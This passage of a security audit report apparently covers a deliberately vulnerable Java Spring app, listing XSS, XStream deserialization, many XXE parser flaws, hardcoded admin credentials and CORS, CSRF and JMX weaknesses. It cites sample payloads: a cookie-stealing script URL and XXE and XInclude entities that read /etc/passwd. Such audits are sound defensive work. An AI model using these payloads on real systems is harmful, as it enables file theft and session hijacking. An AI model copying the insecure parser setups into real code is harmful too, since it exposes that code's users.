@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `reflect` endpoint directly returns the user-controlled `xss` request parameter as the HTTP response body without any encoding or sanitization. Since the response is returned with `@ResponseBody` and no content-type is explicitly set, browsers will interpret the response as HTML. An attacker can craft a URL like `http://localhost:8080/xss/reflect?xss=<script>alert(document.cookie)</script>` to execute arbitrary JavaScript in the victim's browser context, leading to session hijacking, data theft, or other client-side attacks.

### [HIGH] Stored XSS via cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46` and `src/main/java/org/joychou/controller/XSS.java:57-59`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}

@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `/stored/store` endpoint stores the user-controlled `xss` parameter directly into a cookie without any validation or encoding. The `/stored/show` endpoint then retrieves this cookie value and returns it in the HTTP response body without sanitization. An attacker can first set a malicious payload (e.g., `<script>alert(1)</script>`) in the cookie via the store endpoint, then trick a victim into visiting the `/stored/show` endpoint. The victim's browser will execute the stored script, enabling persistent client-side attacks such as session theft or account takeover.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The application deserializes attacker-controlled XML from the HTTP request body using XStream. By explicitly adding `AnyTypePermission.ANY`, the code disables all type restrictions, allowing deserialization of arbitrary classes. An attacker can craft a malicious XML payload (e.g., using `javax.script.ScriptEngineManager` or `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) to achieve remote code execution on the server. This is a well-known XStream deserialization vulnerability (CVE-2016-3674, CVE-2017-7957, etc.) that affects all XStream versions when `AnyTypePermission` is enabled. The impact is complete server compromise.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `xmlReaderVuln` endpoint parses user-supplied XML without disabling external entities or DTDs. An attacker can submit a crafted XML payload with an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read arbitrary files, perform SSRF, or cause denial of service (billion laughs). The response does not directly reflect entity content, but the vulnerability enables blind XXE (e.g., exfiltration via out-of-band HTTP requests).

### [HIGH] XML External Entity (XXE) Injection in SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilderVuln` endpoint parses XML without disabling DTDs or external entities. An attacker can exploit this to read local files, perform SSRF, or trigger denial of service via entity expansion. The vulnerability is exploitable even though the response does not directly echo entity content, as blind XXE can be used for data exfiltration.

### [HIGH] XML External Entity (XXE) Injection in SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReaderVuln` endpoint uses dom4j's SAXReader without disabling external entities. An attacker can inject a malicious DTD to read arbitrary files (e.g., `/etc/passwd`), perform SSRF, or cause resource exhaustion. The lack of output reflection does not prevent exploitation via out-of-band channels.

### [HIGH] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserVuln` endpoint creates a SAXParser without disabling DTDs or external entities. An attacker can exploit this to read local files, perform SSRF, or cause denial of service. The vulnerability is exploitable via blind XXE techniques.

### [HIGH] XML External Entity (XXE) Injection in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `DigesterVuln` endpoint parses XML without disabling external entities. An attacker can inject a malicious DTD to read local files, perform SSRF, or cause denial of service. The vulnerability is exploitable via blind XXE.

### [HIGH] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderVuln` endpoint parses XML without disabling DTDs or external entities. This is especially dangerous because the response directly reflects node text content (lines 245-255), allowing an attacker to read arbitrary files (e.g., `file:///etc/passwd`) and have the content returned in the HTTP response, making it a classic XXE with direct data exfiltration.

### [HIGH] XML External Entity (XXE) Injection via XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderXincludeVuln` endpoint enables XInclude processing without disabling external entities. An attacker can use `<xi:include href="file:///etc/passwd"/>` to read local files. Although the response does not directly reflect the content, the `response()` method logs node values, and blind XXE can be used for exfiltration.

### [HIGH] XML External Entity (XXE) Injection in XMLReader (via SAXParser)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReaderVuln` endpoint obtains an XMLReader from a SAXParser without disabling external entities. An attacker can exploit this to read local files, perform SSRF, or cause denial of service. The vulnerability is exploitable via blind XXE.

### [HIGH] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The `DocumentHelper` endpoint uses dom4j's `DocumentHelper.parseText` without disabling external entities. If the dom4j version is below 2.1.1, this is vulnerable to XXE. An attacker can inject a malicious DTD to read local files, perform SSRF, or cause denial of service. The comment in the code acknowledges the vulnerability is fixed only in dom4j 2.1.1+, implying older versions are vulnerable.

### [HIGH] XML External Entity (XXE) Injection via Spring Data ProjectedPayload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-437`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}

@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The `/xmlbeam/vuln` endpoint uses Spring Data's `@ProjectedPayload` with XMLBeam's `@XBRead` annotation. This combination is vulnerable to CVE-2018-1259, which allows XXE injection when processing XML payloads. An attacker can send a crafted XML request with external entities to read local files or perform SSRF. The response reflects the `userName` value, which can be used to exfiltrate file contents directly.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via Apache POI OOXML file parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application parses an uploaded XLSX file (which is a ZIP archive containing XML files) using Apache POI's `XSSFWorkbook`. The code comment explicitly notes that POI-OOXML versions 3.10 and below are vulnerable to XXE. If the application uses a vulnerable POI version (≤3.10), an attacker can craft a malicious XLSX file containing an XML external entity (XXE) payload in the shared strings or sheet XML. When the file is parsed, the XML parser will resolve the external entity, allowing the attacker to:
  - Read arbitrary local files (e.g., `/etc/passwd`, application config files) and have their contents reflected in the response via cell values.
  - Perform SSRF by referencing internal URLs.
  - Potentially cause denial of service via entity expansion (if using versions ≤3.14).
  
  The vulnerability is directly exploitable by uploading a crafted XLSX file to the `/ooxml/readxlsx` endpoint. The fix is to upgrade to POI-OOXML 3.15 or later, which disables external entity resolution by default.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX Streaming Reader
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application passes an attacker-controlled `MultipartFile` directly to `StreamingReader.builder().open()`. The `xlsx-streamer` library (versions < 2.1.0) processes the XML inside the XLSX archive (e.g., `xl/workbook.xml`) without disabling external entity resolution. An attacker can craft a malicious XLSX file containing an XXE payload in the XML that references external entities (e.g., `file:///etc/passwd` or internal network URLs). When the file is parsed, the library will resolve these entities, leading to local file disclosure, SSRF, or denial of service. The comment in the code itself confirms this is a known XXE vulnerability and that the fix is to upgrade to `xlsx-streamer` 2.1.0 or above. The vulnerable code is reachable via the `/xlsx-streamer/readxlsx` POST endpoint.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses hardcoded credentials (`joychou`/`joychou123` and `admin`/`admin123`) for authentication. These credentials are publicly visible in the source code and can be trivially guessed or extracted by an attacker. An attacker can log in as the `admin` user with full `ADMIN` privileges, gaining unauthorized access to all authenticated endpoints and potentially performing administrative actions. This is a critical authentication weakness that completely bypasses the intended security controls.

### [MEDIUM] CSRF protection can be disabled via configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-33, 53-55`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF protection is controlled by a configuration property `joychou.security.csrf.enabled` that defaults to `false`. If this property is not explicitly set to `true` in the application configuration, CSRF protection is completely disabled. This allows an attacker to perform state-changing requests (e.g., POST) on behalf of an authenticated user without their consent, leading to actions like unauthorized data modification or account changes. The default value of `false` makes this a security misconfiguration risk.

### [MEDIUM] CORS misconfiguration with credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97-102`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
allowOrigins.add("joychou.org");
...
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: The CORS configuration allows the origin `joychou.org` (without a scheme) and sets `allowCredentials(true)`. The origin `joychou.org` is not a valid origin (missing scheme like `http://` or `https://`), which may cause browsers to treat it as `null` origin or fail to match properly. More critically, if an attacker can control a subdomain of `joychou.org` or if the domain is compromised, they can make authenticated cross-origin requests to the `/cors/sec/httpCors` endpoint, potentially accessing sensitive data or performing actions on behalf of authenticated users. The combination of a permissive origin list with credentials enabled increases the risk of cross-origin data theft.

## src/main/resources/logback-online.xml

### [LOW] JMX Configuration Exposed via Logback
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables JMX-based reconfiguration of Logback at runtime. If the application is deployed in an environment where JMX is accessible (e.g., exposed via RMI or local port without authentication), an attacker who can reach the JMX interface could modify logging levels, redirect logs, or potentially trigger denial-of-service by disabling logging. In some configurations, JMX can also be leveraged to invoke arbitrary methods on MBeans, potentially leading to further exploitation. The risk is elevated if the application runs with a permissive security manager or in a shared network where JMX ports are not firewalled. This is a configuration weakness that should be disabled unless strictly required and properly secured.
